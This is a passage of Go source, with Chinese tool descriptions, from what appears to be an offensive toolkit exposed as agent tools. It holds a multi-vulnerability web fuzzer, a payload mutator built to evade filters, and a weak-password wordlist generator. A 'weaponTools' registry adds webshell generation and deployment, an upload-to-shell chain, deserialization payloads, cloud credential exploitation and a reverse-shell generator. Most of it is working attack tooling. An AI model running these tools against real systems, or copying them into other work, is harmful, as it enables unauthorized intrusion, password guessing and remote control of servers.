		"url": rawURL, "param": param, "baseline_status": base.Status, "baseline_size": len(base.Body),
		"payloads_tested": len(results), "interesting": interestingCount,
		"interesting_results": filterInteresting(results), "results": results,
	}, nil
}

func filterInteresting(results []map[string]any) []map[string]any {
	var out []map[string]any
	for _, r := range results {
		if v, _ := r["interesting"].(bool); v {
			out = append(out, r)
		}
	}
	return out
}

func roundFloat(v float64, places int) float64 {
	p := 1.0
	for i := 0; i < places; i++ {
		p *= 10
	}
	return float64(int(v*p+0.5)) / p
}

func fuzzRun(ctx context.Context, args callArgs) (any, error) {
	rawURL, err := requiredURL(args)
	if err != nil {
		return nil, err
	}
	s, err := openSession(args)
	if err != nil {
		return nil, err
	}
	param := args.str("param", "id")
	payloads := splitCSV(args.str("payloads", ""))
	if len(payloads) == 0 {
		payloads = []string{"test", "admin", "1", "true"}
	}
	if len(payloads) > 200 {
		payloads = payloads[:200]
	}
	out, err := fuzzTestPayloads(ctx, s, rawURL, param, payloads)
	if err != nil {
		return nil, err
	}
	return out, nil
}

func fuzzGeneratePayloads(vulnType string, count int) []string {
	if count < 1 {
		count = 20
	}
	if count > 200 {
		count = 200
	}
	var pool []string
	switch strings.ToLower(vulnType) {
	case "sql", "sqli":
		pool = append(pool, sqlErrorPayloads...)
		pool = append(pool, sqlBoolTruePayloads...)
		pool = append(pool, sqlTimePayloads["mysql"]...)
		pool = append(pool, sqlUnionPayloads...)
		pool = append(pool, seedRaws("sqli", "", "error", "boolean", "time", "union")...)
	case "ssrf":
		pool = append(pool, ssrfURLs...)
		pool = append(pool, ssrfInternalProbes...)
		pool = append(pool, seedRaws("ssrf", "", "urls")...)
	case "lfi":
		pool = append(pool, lfiTraversalPayloads...)
		pool = append(pool, lfiEncodingPayloads...)
		pool = append(pool, lfiPHPWrappers...)
		pool = append(pool, lfiProcFDPaths...)
	case "xss":
		pool = append(pool, xssPayloadsForContext("all")...)
	case "ssti":
		pool = append(pool, sstiPayloads...)
		pool = append(pool, sstiBlindPayloads...)
		pool = append(pool, sstiRCEPayloads...)
	case "cmdi":
		pool = append(pool, cmdiOutputPayloads...)
		pool = append(pool, cmdiTimePayloads...)
		pool = append(pool, cmdiOOBPayloads...)
	case "nosqli":
		pool = append(pool, nosqliErrorPayloads...)
		pool = append(pool, nosqliBoolTruePayloads...)
		pool = append(pool, nosqliBoolFalsePayloads...)
		pool = append(pool, nosqliTimePayloads...)
	default:
		pool = append(pool, sqlErrorPayloads...)
		pool = append(pool, xssPolyglots...)
	}
	pool = dedupeStrings(pool)
	// Add deterministic grammar mutations to extend coverage.
	extra := make([]string, 0, len(pool))
	for _, p := range pool {
		extra = append(extra, p+"%00", strings.ReplaceAll(p, " ", "/**/"), strings.ToUpper(p))
	}
	pool = append(pool, dedupeStrings(extra)...)
	if len(pool) == 0 {
		pool = []string{"test", "1", "admin", "true"}
	}
	if len(pool) > count {
		pool = pool[:count]
	}
	return pool
}

func fuzzEngineRun(ctx context.Context, args callArgs) (any, error) {
	rawURL, err := requiredURL(args)
	if err != nil {
		return nil, err
	}
	s, err := openSession(args)
	if err != nil {
		return nil, err
	}
	param := args.str("param", "id")
	vulnType := strings.ToLower(strings.TrimSpace(args.str("vuln_type", "")))
	if vulnType == "" {
		vulnType = "sql"
	}
	switch vulnType {
	case "sql", "sqli", "ssrf", "lfi", "xss", "ssti", "cmdi", "nosqli":
	default:
		return nil, invalidArgs("vuln_type 必须是 sql/ssrf/lfi/xss/ssti/cmdi/nosqli")
	}
	count := clampInt(int(args.intv("count", 20)), 1, 200)
	payloads := fuzzGeneratePayloads(vulnType, count)
	out, err := fuzzTestPayloads(ctx, s, rawURL, param, payloads)
	if err != nil {
		return nil, err
	}
	if results, ok := out["results"].([]map[string]any); ok && len(results) > 30 {
		out["results"] = results[:30]
	}
	out["vuln_type"] = vulnType
	return out, nil
}

// --- payload mutate ---------------------------------------------------------

func payloadMutateRun(ctx context.Context, args callArgs) (any, error) {
	_ = ctx
	payload := args.str("payload", "")
	param := args.str("param", "")
	res := map[string]any{"originals": []string{}, "encoded": []map[string]any{}, "mutations": []map[string]any{}, "param_mutations": []map[string]any{}}
	if payload != "" {
		res["originals"] = []string{payload}
		res["encoded"] = []map[string]any{
			{"method": "raw", "result": payload},
			{"method": "url", "result": url.QueryEscape(payload)},
			{"method": "double_url", "result": url.QueryEscape(url.QueryEscape(payload))},
			{"method": "b64", "result": base64.StdEncoding.EncodeToString([]byte(payload))},
			{"method": "b64url", "result": base64.RawURLEncoding.EncodeToString([]byte(payload))},
			{"method": "hex", "result": hex.EncodeToString([]byte(payload))},
		}
		muts := []string{
			strings.ToUpper(payload),
			strings.ToLower(payload),
			url.QueryEscape(payload),
			url.QueryEscape(url.QueryEscape(payload)),
			strings.ReplaceAll(payload, " ", "/**/"),
			strings.ReplaceAll(payload, " ", "%09"),
			strings.ReplaceAll(payload, " ", "\n"),
			strings.ReplaceAll(payload, "'", "%27"),
			strings.ReplaceAll(payload, "<", "%ef%bc%9c"),
			payload + "%00",
			payload + " ",
			strings.ReplaceAll(payload, "alert", "confirm"),
			strings.ReplaceAll(strings.ReplaceAll(payload, "OR", "oR"), "SELECT", "SeLeCt"),
		}
		muts = dedupeStrings(muts)
		for _, m := range muts {
			res["mutations"] = append(res["mutations"].([]map[string]any), map[string]any{"variant": m})
		}
	}
	if param != "" {
		pm := dedupeStrings([]string{
			param, strings.ToUpper(param), strings.ToLower(param), param + "[]", param + "[0]",
			param + ".", param + "_", param + "%00", param + "[]", "[" + param + "]", param + "1",
		})
		for _, m := range pm {
			res["param_mutations"] = append(res["param_mutations"].([]map[string]any), map[string]any{"variant": m})
		}
	}
	return res, nil
}

// --- wordgen ----------------------------------------------------------------

func wordLeet(w string) string {
	repl := strings.NewReplacer("a", "@", "s", "$", "e", "3", "i", "1", "o", "0", "t", "7", "b", "8", "g", "9")
	out := repl.Replace(strings.ToLower(w))
	if out == w {
		return w
	}
	return out
}

func wordCasing(w string) []string {
	seen := map[string]bool{}
	var out []string
	for _, v := range []string{w, strings.ToUpper(w[:1]) + strings.ToLower(w[1:]), strings.ToUpper(w), strings.ToLower(w)} {
		if v != "" && !seen[v] {
			seen[v] = true
			out = append(out, v)
		}
	}
	return out
}

func wordgenGenerate(keywords []string, years []int, maxSuffix int, leet bool, domains []string) []string {
	if maxSuffix < 0 {
		maxSuffix = 0
	}
	if maxSuffix > 999 {
		maxSuffix = 999
	}
	var seeds []string
	for _, kw := range keywords {
		kw = strings.TrimSpace(kw)
		if kw == "" {
			continue
		}
		for _, text := range dedupeStrings([]string{kw, strings.ToLower(kw)}) {
			seeds = append(seeds, wordCasing(text)...)
			if leet {
				seeds = append(seeds, wordLeet(text))
			}
		}
		for _, g := range []string{"!", "@", "#", ".", "_"} {
			seeds = append(seeds, kw+g)
		}
	}
	base := dedupeStrings(seeds)
	out := append([]string{}, base...)
	var suffixed []string
	for _, w := range base {
		for n := 0; n <= maxSuffix; n++ {
			suffixed = append(suffixed, fmt.Sprintf("%s%d", w, n))
		}
		for _, y := range years {
			suffixed = append(suffixed, fmt.Sprintf("%s%d", w, y))
		}
		if len(out)+len(suffixed) > 100000 {
			break
		}
	}
	out = append(out, dedupeStrings(suffixed)...)
	var domainForms []string
	for _, d := range domains {
		d = strings.TrimSpace(strings.TrimLeft(d, "@"))
		if d == "" {
			continue
		}
		for _, kw := range keywords {
			kw = strings.TrimSpace(kw)
			if kw != "" && !strings.Contains(kw, "@") {
				domainForms = append(domainForms, kw+"@"+d)
			}
		}
	}
	out = append(out, dedupeStrings(domainForms)...)
	return dedupeStrings(out)
}

func parseYears(vals []string) []int {
	var out []int
	seen := map[int]bool{}
	add := func(n int) {
		if n >= 1970 && n <= 2100 && !seen[n] {
			seen[n] = true
			out = append(out, n)
		}
	}
	for _, v := range vals {
		v = strings.TrimSpace(v)
		if strings.Contains(v, "-") {
			parts := strings.SplitN(v, "-", 2)
			var a, b int
			if _, err := fmt.Sscanf(parts[0], "%d", &a); err == nil {
				if _, err2 := fmt.Sscanf(parts[1], "%d", &b); err2 == nil {
					if b < a {
						a, b = b, a
					}
					for n := a; n <= b && len(out) < 50; n++ {
						add(n)
					}
				}
			}
			continue
		}
		var n int
		if _, err := fmt.Sscanf(v, "%d", &n); err == nil {
			add(n)
		}
	}
	return out
}

func wordgenWrite(outPath string, words []string) (string, error) {
	data := []byte(strings.Join(words, "\n") + "\n")
	if _, err := writeSafeFile(outPath, data, 0o600); err != nil {
		return "", err
	}
	return outPath, nil
}

func wordgenRun(ctx context.Context, args callArgs) (any, error) {
	_ = ctx
	outPath := strings.TrimSpace(args.str("out", ""))
	if merge := splitCSV(args.str("merge", "")); len(merge) > 0 {
		var words []string
		for _, f := range merge {
			data, err := readSafeFile(f, 5<<20)
			if err != nil {
				return nil, err
			}
			for _, line := range strings.Split(strings.ReplaceAll(string(data), "\r\n", "\n"), "\n") {
				line = strings.TrimSpace(line)
				if line != "" {
					words = append(words, line)
				}
			}
			if len(words) > 200000 {
				words = words[:200000]
				break
			}
		}
		words = dedupeStrings(words)
		res := map[string]any{"merged": len(words), "count": len(words), "out": outPath, "sample": limitStrings(words, 50)}
		if outPath != "" {
			if _, err := wordgenWrite(outPath, words); err != nil {
				return nil, err
			}
			res["out_written"] = true
		}
		return res, nil
	}
	if args.boolv("list_bundled") {
		names := append([]string{}, bundledNames...)
		total := 0
		counts := map[string]int{}
		for _, n := range names {
			ws, err := bundledWordlist(n)
			if err == nil {
				counts[n] = len(ws)
				total += len(ws)
			}
		}
		return map[string]any{"bundled": names, "names": names, "counts": counts, "total": total}, nil
	}
	if bundled := splitCSV(args.str("bundled", "")); len(bundled) > 0 {
		var words []string
		for _, name := range bundled {
			name = strings.TrimSuffix(name, ".txt")
			ws, err := bundledWordlist(name)
			if err != nil {
				return nil, invalidArgs("未知内置字典: " + name)
			}
			words = append(words, ws...)
		}
		words = dedupeStrings(words)
		res := map[string]any{"count": len(words), "from": bundled, "out": outPath, "sample": limitStrings(words, 50)}
		if outPath != "" {
			if _, err := wordgenWrite(outPath, words); err != nil {
				return nil, err
			}
			res["out_written"] = true
		}
		return res, nil
	}
	keywords := splitCSV(args.str("keywords", ""))
	if len(keywords) == 0 {
		return nil, invalidArgs("wordgen 需要 keywords 或 bundled 或 merge")
	}
	if len(keywords) > 50 {
		keywords = keywords[:50]
	}
	maxSuffix := clampInt(int(args.intv("max_suffix", 99)), 0, 999)
	years := parseYears(args.list("years"))
	words := wordgenGenerate(keywords, years, maxSuffix, !args.boolv("no_leet"), splitCSV(args.str("domains", "")))
	res := map[string]any{
		"generated": len(words), "count": len(words), "out": outPath,
		"sample": limitStrings(words, 50), "total": len(words),
	}
	if len(words) <= 5000 {
		res["words"] = words
	}
	if outPath != "" {
		if _, err := wordgenWrite(outPath, words); err != nil {
			return nil, err
		}
		res["out_written"] = true
	}
	return res, nil
}

// --- tool registration ------------------------------------------------------

func weaponTools() []toolDef {
	return []toolDef{
		netTool("cloud-pwn", "云凭据解析与利用检查（AWS/GCP/Azure，支持 raw 或文件）", []argSpec{
			optStr("raw", "原始凭据文本"),
			optStr("file", "从文件读取凭据（受文件根目录限制）"),
			enumArg("cloud", "云平台提示", false, "aws", "gcp", "azure"),
		}, cloudPwnRun),
		netTool("webshell", "WebShell 代码生成与部署（PHP/ASP/ASPX/JSP/Flask/Node）", []argSpec{
			optStr("url", "部署目标 URL（deploy=true 时必填）"),
			enumArg("type", "WebShell 类型", false, "php_cmd", "php_exec", "php_b64", "asp_cmd", "aspx_cmd", "jsp_cmd", "python_flask", "node_express"),
			enumArg("encode", "输出编码", false, "raw", "b64", "url"),
			optBool("deploy", "尝试上传部署"),
			optStr("path", "部署文件名/路径"),
		}, webshellRun),
		netTool("upload-shell", "上传绕过→落地 WebShell→验证执行整条链", injectArgs("file",
			optStr("action", "上传处理端点（默认从表单解析）"),
			optStr("exec_cmd", "命中后执行的命令（默认只回显随机 marker）"),
		), uploadShellRun),
		netTool("deser-weaponize", "反序列化载荷生成与检测（PHP/Java/Python/YAML/Node）", []argSpec{
			optStr("url", "目标 URL（可选，提供时发送探测）"),
			optStr("param", "承载载荷的参数名（可选，默认原始 body）"),
		}, deserWeaponizeRun),
		localTool("reverse-shell", "反弹 Shell 生成器（多语言模板与编码）", []argSpec{
			optStr("lhost", "回连主机（默认 LHOST）"),
			intArg("lport", "回连端口（默认 4444）", false, 1, 65535),
			enumArg("encode", "编码方式", false, "raw", "url", "b64", "ps_b64"),
		}, true, true, reverseShellRun),
		netTool("fuzz", "自定义 Payload 模糊测试（响应差分、反射与耗时分析）", []argSpec{
			urlArg(),
			optStr("param", "参数名（默认 id）"),
			optStr("payloads", "逗号分隔的自定义 Payload（默认 test,admin,1,true）"),
		}, fuzzRun),
		localTool("payload-mutate", "Payload 编码与变异（URL/Base64/Hex/注释/大小写等）", []argSpec{
			optStr("payload", "原始 Payload"),
			optStr("param", "参数名（生成参数名变体）"),
		}, true, true, payloadMutateRun),
		netTool("fuzz-engine", "语法生成式模糊测试（按漏洞类型生成 Payload 并测试）", []argSpec{
			urlArg(),
			optStr("param", "参数名（默认 id）"),
			optStr("vuln_type", "漏洞类型：sql/ssrf/lfi/xss/ssti/cmdi/nosqli（默认 sql）"),
			intArg("count", "生成 Payload 数量（默认 20）", false, 1, 200),
		}, fuzzEngineRun),
		localTool("wordgen", "弱口令/定制字典生成、内置字典与文件合并", []argSpec{
			optStr("keywords", "种子词，逗号分隔（公司/产品/用户名/拼音）"),
			optStrArray("years", "年份数组（如 2024、2025，或 2020-2026）"),
			intArg("max_suffix", "数字后缀上限 0-N（默认 99）", false, 0, 999),
			optBool("no_leet", "不生成 leet 变体"),
			optStr("domains", "邮箱域名，逗号分隔"),
			optStr("bundled", "合并内置字典（top_users/top_passwords/top_passwords_cn）"),
			optBool("list_bundled", "列出内置字典及总条数"),
			optStr("merge", "合并去重多个文件，逗号分隔"),
			optStr("out", "输出文件路径（受文件根目录限制，0600 写入）"),
		}, false, true, wordgenRun),
	}
}

var _ = json.Valid
